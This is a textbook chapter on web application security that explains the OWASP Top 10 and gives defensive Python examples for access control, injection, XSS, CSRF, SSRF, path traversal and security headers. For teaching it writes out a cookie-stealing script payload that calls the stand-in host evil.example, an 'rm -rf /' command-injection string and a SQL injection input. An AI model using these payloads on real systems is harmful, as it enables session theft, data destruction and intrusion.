# Chapter 7: Web application security


Web applications are where most organisations meet the internet: shops, banking portals, booking systems, internal tools and the APIs behind every mobile app. They take input from anyone in the world and turn it into database queries, files, emails and payments, which makes them the most attacked software there is. This chapter explains the main classes of web vulnerability, shows each one in a few lines of runnable Python, and gives the fix. Every example runs locally; none needs, or should be pointed at, a site you do not own.

## 7.1 How web applications work, from a security view

A browser sends an **HTTP request** (a method such as GET or POST, a path, headers and sometimes a body) and the server returns a **response** (a status code, headers and a body, usually HTML or JSON). HTTP itself is stateless, so applications remember who you are with a **session**: after you log in, the server gives the browser a random session identifier in a **cookie**, and the browser sends it back with every request. Anyone who steals that cookie is you, as far as the server is concerned.

Browsers enforce the **same-origin policy**: a script loaded from one origin (the combination of scheme, host and port, such as `https://shop.example`) cannot read responses from another origin. It is the most important security boundary on the web, and many attacks are attempts to get around it.

The single most important rule of web security follows from where code runs. Everything in the browser, including JavaScript validation, hidden form fields, prices in the page and the cookies themselves, is under the user’s control and can be changed with built-in developer tools or an intercepting proxy. So: **never trust the client.** Every check that matters must happen on the server.

## 7.2 The OWASP Top 10

The **Open Worldwide Application Security Project (OWASP)** is a non-profit community that publishes free guidance on application security. Its best-known document, the OWASP Top 10, ranks the most critical web application security risks using data from hundreds of thousands of applications and a community survey. The current edition, released in late 2025, is:

| Rank | Category | In one sentence |
| --- | --- | --- |
| A01:2025 | Broken Access Control | Users can act outside their permissions, such as seeing other people’s data |
| A02:2025 | Security Misconfiguration | Insecure defaults, unnecessary features, verbose errors, missing hardening |
| A03:2025 | Software Supply Chain Failures | Vulnerable, malicious or compromised components, build systems and dependencies |
| A04:2025 | Cryptographic Failures | Sensitive data exposed through missing or weak cryptography |
| A05:2025 | Injection | Untrusted input is interpreted as code or commands: SQL, OS commands, cross-site scripting |
| A06:2025 | Insecure Design | Missing or ineffective security controls at the design level |
| A07:2025 | Authentication Failures | Weaknesses in confirming identity and managing sessions |
| A08:2025 | Software or Data Integrity Failures | Trusting code, updates or data without checking their integrity |
| A09:2025 | Security Logging and Alerting Failures | Attacks are not recorded, noticed or acted on |
| A10:2025 | Mishandling of Exceptional Conditions | Errors and unusual states lead to crashes, data exposure or failing open |

([OWASP Top 10:2025](https://owasp.org/Top10/2025/)). The 2025 edition added two categories, software supply chain failures and mishandling of exceptional conditions, and folded server-side request forgery into broken access control. OWASP publishes separate lists for APIs, mobile applications and large language model applications, and its Cheat Sheet Series gives concrete defensive guidance for almost every topic in this chapter.

## 7.3 Broken access control

Broken access control has been ranked first since 2021, and the most common form is simple. An application checks that you are logged in, then fetches whatever record you ask for by its ID. Change the ID in the URL from your invoice to someone else’s, and the application cheerfully shows it. This is called an **insecure direct object reference (IDOR)** or, in API terms, broken object-level authorisation.

```python
"""Broken access control: checking login is not enough; check ownership of each object."""
INVOICES = {
    1001: {"owner": "ana", "total": "42.00"},
    1002: {"owner": "ben", "total": "1,250.00"},
}

def get_invoice_broken(current_user, invoice_id):
    if current_user is None:
        raise PermissionError("login required")
    return INVOICES[invoice_id]                      # any logged-in user, any invoice

def get_invoice_fixed(current_user, invoice_id):
    if current_user is None:
        raise PermissionError("login required")
    invoice = INVOICES.get(invoice_id)
    if invoice is None or invoice["owner"] != current_user:
        raise PermissionError("not found")           # same answer as a missing invoice
    return invoice

print("broken, ana asks for 1002:", get_invoice_broken("ana", 1002))
try:
    get_invoice_fixed("ana", 1002)
except PermissionError as e:
    print("fixed,  ana asks for 1002:", e)
print("fixed,  ana asks for 1001:", get_invoice_fixed("ana", 1001))
```

Output:

```text
broken, ana asks for 1002: {'owner': 'ben', 'total': '1,250.00'}
fixed,  ana asks for 1002: not found
fixed,  ana asks for 1001: {'owner': 'ana', 'total': '42.00'}
```

The fix checks ownership on the server for every object, every time (complete mediation, Section 2.4). It also answers “not found” rather than “forbidden”, so an attacker cannot use the difference to learn which invoice numbers exist. Random, unguessable IDs make enumeration harder but are not a substitute for the check. Other forms of broken access control include reaching admin pages by guessing their URL, changing a `role=user` field to `role=admin` in a request, and performing actions (deleting, refunding) that the interface hides but the server does not forbid. The reliable defence is a central authorisation layer that denies by default, combined with automated tests that try each endpoint as the wrong user.

## 7.4 Injection

**Injection** happens when untrusted input is mixed into something that will be interpreted as code: a database query, an operating system command, a template, an HTML page. The input breaks out of its intended place as data and becomes instructions.

### SQL injection

The classic example is **SQL injection**. Here an application builds a query by pasting the user’s input into a string:

```python
"""SQL injection: why building queries from strings is dangerous, and the fix."""
import sqlite3

db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users (name TEXT, password_hash TEXT, role TEXT)")
db.executemany("INSERT INTO users VALUES (?, ?, ?)",
               [("rosa", "argon2-hash-1", "admin"), ("tom", "argon2-hash-2", "staff")])

def find_user_unsafe(name):
    query = f"SELECT name, role FROM users WHERE name = '{name}'"   # DON'T
    print("  query sent:", query)
    return db.execute(query).fetchall()

def find_user_safe(name):
    query = "SELECT name, role FROM users WHERE name = ?"            # DO
    return db.execute(query, (name,)).fetchall()

attack = "nobody' OR '1'='1"
print("Unsafe, normal input:", find_user_unsafe("tom"))
print("Unsafe, attack input:", find_user_unsafe(attack))
print("Safe, normal input:  ", find_user_safe("tom"))
print("Safe, attack input:  ", find_user_safe(attack))
```

Output:

```text
  query sent: SELECT name, role FROM users WHERE name = 'tom'
Unsafe, normal input: [('tom', 'staff')]
  query sent: SELECT name, role FROM users WHERE name = 'nobody' OR '1'='1'
Unsafe, attack input: [('rosa', 'admin'), ('tom', 'staff')]
Safe, normal input:   [('tom', 'staff')]
Safe, attack input:   []
```

The attacker’s single quote closed the string early, and `OR '1'='1'`, which is always true, turned a lookup of one user into a dump of every user. In a real application the same flaw can bypass logins, read any table, modify data and sometimes run commands on the database server. The fix is a **parameterised query** (also called a prepared statement): the query’s structure is sent separately from the data, so the database never interprets the input as SQL, whatever characters it contains. Object-relational mappers such as SQLAlchemy and Django’s ORM parameterise automatically, as long as developers do not fall back to building raw SQL strings. Escaping special characters by hand, or filtering out “dangerous” words, is fragile and should not be relied on.

### Other injection

The same pattern appears wherever strings become code:

- **OS command injection**: building a shell command from input, such as `os.system("ping " + host)`, lets input like `8.8.8.8; rm -rf /` run extra commands. Pass arguments as a list to `subprocess.run(["ping", "-c", "1", host])` with no shell, and validate the input against what you expect.
- **Template injection**: user input placed into a server-side template’s source can execute code on the server.
- **LDAP, XPath and NoSQL injection**: the same idea against other query languages.
- **Prompt injection**: instructions hidden in text that an AI model reads, such as a web page or document, can override what the application intended the model to do. It is the top risk in OWASP’s list for large language model applications, and it is hard to fix completely because models do not reliably separate instructions from data. The defences are architectural: limit what the model can do, treat its output as untrusted, and require human approval for consequential actions.

The general rule: keep code and data separate, and when they must meet, use an interface designed for it (parameters, argument lists, auto-escaping templates).

## 7.5 Cross-site scripting

**Cross-site scripting (XSS)** is injection into a web page. If an application places user input into HTML without escaping it, an attacker can supply input containing JavaScript, which then runs in other users’ browsers with the full authority of the site: reading their data, acting as them, or rewriting the page to capture what they type.

```python
"""Cross-site scripting: user input placed in a page must be escaped for HTML."""
import html

comment = '<script>fetch("https://evil.example/?c=" + document.cookie)</script>'

unsafe_page = f"<p>Latest review: {comment}</p>"
safe_page = f"<p>Latest review: {html.escape(comment)}</p>"
print("UNSAFE:", unsafe_page)
print("SAFE:  ", safe_page)
```

Output:

```text
UNSAFE: <p>Latest review: <script>fetch("https://evil.example/?c=" + document.cookie)</script></p>
SAFE:   <p>Latest review: &lt;script&gt;fetch(&quot;https://evil.example/?c=&quot; + document.cookie)&lt;/script&gt;</p>
```

In the unsafe page, every visitor’s browser would run the script and send their cookies to the attacker. In the safe page, the special characters are converted to HTML entities, so the browser displays the text instead of executing it.

There are three kinds of XSS. **Stored XSS** saves the payload (in a review, profile or message) so it attacks everyone who views it. **Reflected XSS** bounces the payload off the server in the response to a crafted link the victim is tricked into clicking. **DOM-based XSS** happens entirely in the browser, when JavaScript takes data from the URL or elsewhere and writes it into the page unsafely.

Defences, in layers:

1. **Context-aware output encoding.** Escape data for the exact place it goes: HTML body, HTML attribute, JavaScript, URL or CSS each need different encoding. Modern frameworks and template engines such as React, Jinja2 and Django templates escape by default; most XSS appears where developers bypass that default.
2. **Safe APIs in the browser.** Use `textContent` instead of `innerHTML`, and sanitise any HTML that must be accepted with a maintained library such as DOMPurify.
3. **Content Security Policy (CSP)**, a response header that tells the browser which scripts may run (Section 7.10). A strict CSP stops most injected scripts from executing even when an escaping bug slips through.
4. **HttpOnly cookies**, which JavaScript cannot read, so a successful XSS cannot simply steal the session cookie.

## 7.6 Cross-site request forgery

Browsers automatically attach a site’s cookies to requests sent to that site, even when the request was triggered by a different site. **Cross-site request forgery (CSRF)** abuses this: a malicious page contains a hidden form that submits to `https://bank.example/transfer`, and if the victim is logged in to the bank, their browser sends the session cookie along and the transfer happens.

Defences:

- **SameSite cookies.** The `SameSite=Lax` or `Strict` cookie attribute tells the browser not to send the cookie on cross-site requests (Lax still allows top-level navigation by GET). Modern browsers treat cookies as Lax by default, which has made CSRF much rarer.
- **Anti-CSRF tokens.** The server puts a random token in each form and rejects submissions without the right token, which a malicious site cannot read thanks to the same-origin policy.
- **Never change state with GET requests**, and require re-authentication for the most sensitive actions such as changing an email address or password.

## 7.7 Server-side request forgery

Many applications fetch URLs on a user’s behalf: importing a profile picture from a link, generating link previews, calling webhooks. **Server-side request forgery (SSRF)** tricks the server into fetching a URL the attacker chooses, including internal addresses the attacker cannot reach directly. The most valuable target in the cloud is the **instance metadata service** at `169.254.169.254` (Section 3.2), which on many platforms hands out temporary credentials for the server’s cloud role. In the 2019 Capital One breach, an SSRF flaw in a misconfigured web application firewall was used to obtain such credentials and copy data on more than 100 million people from cloud storage.

Defences combine several layers:

- validate URLs against an **allowlist** of permitted destinations where possible;
- otherwise block requests to private, loopback, link-local and reserved addresses, after resolving the hostname;
- disable unneeded URL schemes such as `file://`;
- on the network side, stop application servers reaching internal services they do not need;
- in the cloud, require the session-token version of the metadata service (such as AWS IMDSv2), which simple SSRF requests cannot satisfy, and give servers least-privilege roles.

A basic URL check looks like this:

```python
"""Defending a 'fetch this URL for me' feature against server-side request forgery."""
import ipaddress, socket
from urllib.parse import urlparse

def is_safe_url(url: str) -> bool:
    parts = urlparse(url)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        return False
    try:                                   # check EVERY address the name resolves to
        infos = socket.getaddrinfo(parts.hostname, parts.port or 443)
    except socket.gaierror:
        return False
    for *_, sockaddr in infos:
        ip = ipaddress.ip_address(sockaddr[0])
        if ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_reserved:
            return False
    return True

for url in ["http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:8080/admin",
            "http://localhost/", "file:///etc/passwd", "http://10.0.0.5/"]:
    print(f"{url:45} {'allowed' if is_safe_url(url) else 'BLOCKED'}")
```

Output:

```text
http://169.254.169.254/latest/meta-data/      BLOCKED
http://127.0.0.1:8080/admin                   BLOCKED
http://localhost/                             BLOCKED
file:///etc/passwd                            BLOCKED
http://10.0.0.5/                              BLOCKED
```

This check is necessary but not sufficient, which is why the other layers matter. An attacker can use **DNS rebinding**, a domain that resolves to a public address when checked and a private one a moment later when fetched, or a public URL that redirects to an internal one. Robust implementations connect to the exact address they validated, refuse redirects or re-validate each one, and run the fetcher in a network zone that has no route to internal services.

## 7.8 Path traversal and file uploads

When an application builds a file path from user input, sequences like `../` can climb out of the intended folder and read or overwrite other files, an attack called **path traversal**. The fix is to resolve the full path and confirm it is still inside the allowed directory:

```python
"""Path traversal: keep user-supplied file names inside the intended folder."""
import os

BASE = os.path.realpath("uploads")

def safe_path(filename: str) -> str:
    path = os.path.realpath(os.path.join(BASE, filename))
    if os.path.commonpath([BASE, path]) != BASE:
        raise PermissionError(f"blocked: {filename}")
    return path

os.makedirs("uploads", exist_ok=True)
for name in ["menu.pdf", "../../etc/passwd", "/etc/shadow", "photos/../menu.pdf"]:
    try:
        print(f"{name:20} -> {os.path.relpath(safe_path(name))}")
    except PermissionError as e:
        print(f"{name:20} -> {e}")
```

Output:

```text
menu.pdf             -> uploads/menu.pdf
../../etc/passwd     -> blocked: ../../etc/passwd
/etc/shadow          -> blocked: /etc/shadow
photos/../menu.pdf   -> uploads/menu.pdf
```

Note the third case: `os.path.join` discards the base entirely when given an absolute path, a surprise that has caused real vulnerabilities. Resolving with `realpath` also follows symbolic links, which could otherwise point outside the folder.

File uploads add more risks. An uploaded file with a server-side script extension might be executed by the web server; an image might contain a malicious payload for a vulnerable image library; a huge file might exhaust storage. Defences: generate your own file names rather than trusting the user’s, check type by content rather than extension, limit sizes, store uploads outside the web root or in separate object storage, serve them from a different domain, and scan them for malware.

## 7.9 Authentication and session failures

Chapter 5 covered authentication in depth. In web applications, the recurring failures are:

- **Credential stuffing**: attackers try username and password pairs leaked from other sites, at huge scale, relying on reuse. Defences are MFA, checking passwords against breach lists, rate limiting, bot detection and monitoring for many failed logins across many accounts from one source.
- **Weak session management**: session IDs that are predictable, exposed in URLs, not renewed after login (allowing **session fixation**, where the attacker plants a known session ID before the victim logs in) or never expired. Use the framework’s session handling, generate IDs with a CSPRNG, issue a new ID at login, expire sessions, and set cookie attributes correctly.
- **User enumeration**: login, registration or reset pages that reveal whether an account exists (Section 2.9).
- **Missing rate limits** on login, reset and one-time-code endpoints, allowing unlimited guessing. A six-digit code has only a million possibilities.

Cookie attributes are a compact checklist: `Secure` (send only over HTTPS), `HttpOnly` (not readable by JavaScript), `SameSite=Lax` or `Strict` (not sent cross-site), a narrow `Path` and `Domain`, and a sensible expiry.

## 7.10 Misconfiguration and security headers

Security misconfiguration ranks second in the 2025 Top 10 because so much can be misconfigured: default admin passwords, directory listings left on, debug modes that show stack traces and secrets in error pages, sample applications left installed, unnecessary HTTP methods enabled, permissive cross-origin settings, and cloud storage left public (Chapter 8). The defences are the hardening steps of Section 6.5 applied to web servers and frameworks: minimal installs, secure defaults, generic error messages for users with details only in server logs, and automated configuration checks.

Browsers also support **security headers** that turn on extra protections. This test server sends the important ones:

```python
"""A test web server that sends common security headers."""
from http.server import HTTPServer, SimpleHTTPRequestHandler

SECURITY_HEADERS = {
    "Content-Security-Policy": "default-src 'self'; script-src 'self'; frame-ancestors 'none'",
    "Strict-Transport-Security": "max-age=31536000; includeSubDomains",
    "X-Content-Type-Options": "nosniff",
    "Referrer-Policy": "strict-origin-when-cross-origin",
    "Permissions-Policy": "camera=(), microphone=(), geolocation=()",
}

class Handler(SimpleHTTPRequestHandler):
    server_version = "demo"          # don't advertise software versions
    sys_version = ""
    def end_headers(self):
        for name, value in SECURITY_HEADERS.items():
            self.send_header(name, value)
        self.send_header("Set-Cookie", "session=abc123; Secure; HttpOnly; SameSite=Lax; Path=/")
        super().end_headers()

HTTPServer(("127.0.0.1", 8000), Handler).serve_forever()
```

With it running, ask for just the headers (the date, length and modification-time headers are omitted here):

```console
$ curl -sI http://127.0.0.1:8000/
HTTP/1.0 200 OK
Server: demo 
Content-type: text/html; charset=utf-8
Content-Security-Policy: default-src 'self'; script-src 'self'; frame-ancestors 'none'
Strict-Transport-Security: max-age=31536000; includeSubDomains
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=()
Set-Cookie: session=abc123; Secure; HttpOnly; SameSite=Lax; Path=/
```

| Header | What it does |
| --- | --- |
| Content-Security-Policy | Limits where scripts, styles, images and frames may load from; `frame-ancestors 'none'` also stops other sites framing the page, which defeats **clickjacking** (tricking users into clicking hidden buttons) |
| Strict-Transport-Security | Tells browsers to use only HTTPS for this site for a year (Section 4.9). Browsers ignore it over plain HTTP, so it only takes effect on a real HTTPS site |
| X-Content-Type-Options: nosniff | Stops browsers guessing a file’s type, which could turn an uploaded text file into a script |
| Referrer-Policy | Limits how much of the page URL is sent to other sites in the `Referer` header, protecting tokens in URLs |
| Permissions-Policy | Turns off powerful browser features the site does not use |

Headers are cheap and valuable, but they are a second layer. A CSP does not excuse unescaped output, and HSTS does not fix a weak TLS configuration.

## 7.11 Software supply chain

Modern applications are mostly other people’s code. A typical web project pulls in hundreds or thousands of open-source packages, directly and through their own dependencies, plus container base images, build tools and third-party scripts loaded into the browser. The 2025 Top 10 gave this its own category, third on the list. The risks include:

- **Known vulnerabilities** in dependencies, as with Log4Shell (Section 1.2).
- **Malicious packages**: **typosquatting** (publishing `reqeusts` to catch people who mistype `requests`), **dependency confusion** (publishing a public package with the same name as a company’s internal one, so build tools fetch the attacker’s version), and hijacked maintainer accounts pushing poisoned updates.
- **Compromised build systems**, as with SolarWinds, and compromised maintainers, as with the XZ backdoor.
- **Third-party scripts** in the browser, such as analytics or chat widgets, which run with full access to every page that includes them.

Defences:

| Practice | What it does |
| --- | --- |
| Software composition analysis (SCA) | Scans dependencies against vulnerability databases; tools include GitHub Dependabot, OWASP Dependency-Check, `pip-audit` and `npm audit` |
| Lock files and pinned versions | Make builds reproducible and stop silent upgrades to a compromised release |
| Software bill of materials (SBOM) | A machine-readable inventory of every component in a product, in formats such as SPDX and CycloneDX, so you can answer “are we affected?” in minutes |
| Signed artifacts and provenance | Sign builds and record how they were made (for example with Sigstore and the SLSA framework) so consumers can verify them |
| Private registries and scoped names | Defeat dependency confusion |
| Subresource Integrity | A hash in the `<script>` tag so the browser refuses a third-party script that has changed |
| Fewer dependencies | Every package you do not add cannot hurt you |

## 7.12 APIs

Mobile apps, single-page web apps and partner integrations all talk to back-end **APIs**, usually JSON over HTTP. APIs suffer every vulnerability above, plus some of their own, and they are often less carefully protected than the visible website because nobody sees them. OWASP’s API Security Top 10 (2023 edition) is led by **broken object-level authorisation**, the API name for IDOR, followed by broken authentication and broken object-property-level authorisation, which covers APIs that return more fields than the client needs (exposing internal data) or accept more fields than they should (letting a client set `"is_admin": true`, called **mass assignment**). Other entries include unrestricted resource consumption (no rate limits or size limits) and poor inventory of old API versions still running. Defences: authorisation checks per object and per field, explicit allowlists of accepted and returned fields, rate limits, an API gateway with central authentication, and an inventory of every API and version in production.

## 7.13 Building security in: the secure development lifecycle

Finding vulnerabilities after release is expensive; preventing them is cheap. A **secure software development lifecycle (SSDLC)** builds security activities into every stage, an approach often called **shifting left**:

| Stage | Security activity |
| --- | --- |
| Requirements | Identify security and privacy requirements; classify the data involved |
| Design | Threat model new features (Section 2.8); use proven frameworks and patterns |
| Implementation | Secure coding standards; peer code review; secrets kept out of code |
| Build | **Static application security testing (SAST)** scans source code for vulnerable patterns; SCA scans dependencies; secret scanning |
| Test | **Dynamic application security testing (DAST)** probes the running application; security unit tests for access control |
| Release | Penetration testing for significant changes; signed builds |
| Operate | Monitoring and logging; vulnerability disclosure programme or bug bounty; fast patching |

Frameworks such as the NIST Secure Software Development Framework (SP 800-218) and OWASP SAMM help organisations measure and improve these practices. Penetration testing, in which authorised testers attack the application as a real adversary would, is the subject of the ethical hacking books in this library.

## 7.14 Worked example: reviewing a feature before release

A developer submits a new “order history” feature for a bakery’s web shop. The endpoint is `GET /api/orders?user_id=57&sort=date`, which returns a customer’s orders as JSON, and a page that shows them with each order’s delivery note. A security review, using this chapter as a checklist, produces these findings:

| Finding | Category | Risk | Fix |
| --- | --- | --- | --- |
| The endpoint returns orders for whatever `user_id` is passed; changing 57 to 58 shows another customer’s orders | Broken access control (IDOR) | High: every customer’s addresses and orders exposed | Ignore `user_id` from the client; use the ID from the authenticated session |
| `sort` is pasted into the SQL `ORDER BY` clause | SQL injection | High | Map allowed values (`date`, `total`) to fixed column names; reject anything else |
| Delivery notes, typed by customers, are inserted into the page with `innerHTML` | Stored XSS | High: a note could run script in the staff dashboard too | Use `textContent`; add a strict CSP |
| The JSON includes each order’s internal fraud score and full card BIN | Excessive data exposure | Medium | Return only the fields the page needs |
| No rate limit on the endpoint | Resource consumption, enumeration | Medium | Rate-limit per session |
| Errors return a stack trace including the database host name | Security misconfiguration | Low to medium | Generic error responses; log details server-side |
| No audit log of which staff viewed which orders | Logging failure | Low | Log access to personal data |

Three high-risk issues in one small feature is not unusual; it is why review matters. Each fix is a few lines, and automated tests for each (a request as the wrong user, a malicious sort value, a note containing a script tag) stop them coming back.

## Exercises

1. Explain why “never trust the client” means a price shown in a hidden form field must not be used by the server when charging a card.
2. Run `idor.py`, then change the fixed function so administrators may view any invoice while customers may view only their own. Test both cases.
3. In `sqli.py`, change the attack string so that the unsafe function returns only the `rosa` row. Then explain why the safe version is immune to any such change.
4. Why can a parameterised query not protect a column name in `ORDER BY`, and how should a program handle user-chosen sort orders?
5. Classify each as stored, reflected or DOM-based XSS: (a) a forum signature containing a script; (b) a search page that prints “no results for” followed by the search term; (c) JavaScript that reads `location.hash` and writes it into the page with `innerHTML`.
6. Explain how SameSite cookies prevent CSRF, and why changing state with GET requests is still a bad idea.
7. Explain DNS rebinding and describe how you would change `is_safe_url` and the fetching code so that a rebinding attack fails.
8. Write a function for `traversal.py` that also rejects file names containing anything other than letters, digits, hyphens, underscores and a single dot, and explain why an allowlist is stronger than a blocklist.
9. Start `headers_server.py` and use `curl -sI` to confirm its headers. Then write a CSP that also allows images from `https://images.bakery.example` and scripts from nowhere except the site itself.
10. A company discovers a critical vulnerability in a popular open-source library. Explain how an SBOM and SCA tooling help it respond, and what it would have to do without them.

## Key takeaways

- Never trust the client; every important check happens on the server.
- Broken access control is the top web risk: check authorisation for every object on every request, deny by default.
- Injection comes from mixing code and data. Parameterised queries, argument lists and auto-escaping templates keep them apart.
- Escape output for its context and use CSP and HttpOnly cookies against XSS; SameSite cookies and tokens stop CSRF.
- SSRF turns the server against its own network; block internal destinations and protect cloud metadata.
- Security headers, careful configuration and supply-chain hygiene (SCA, lock files, SBOMs, signed builds) close common gaps.
- Build security into every stage of development; a short review before release finds most serious flaws.
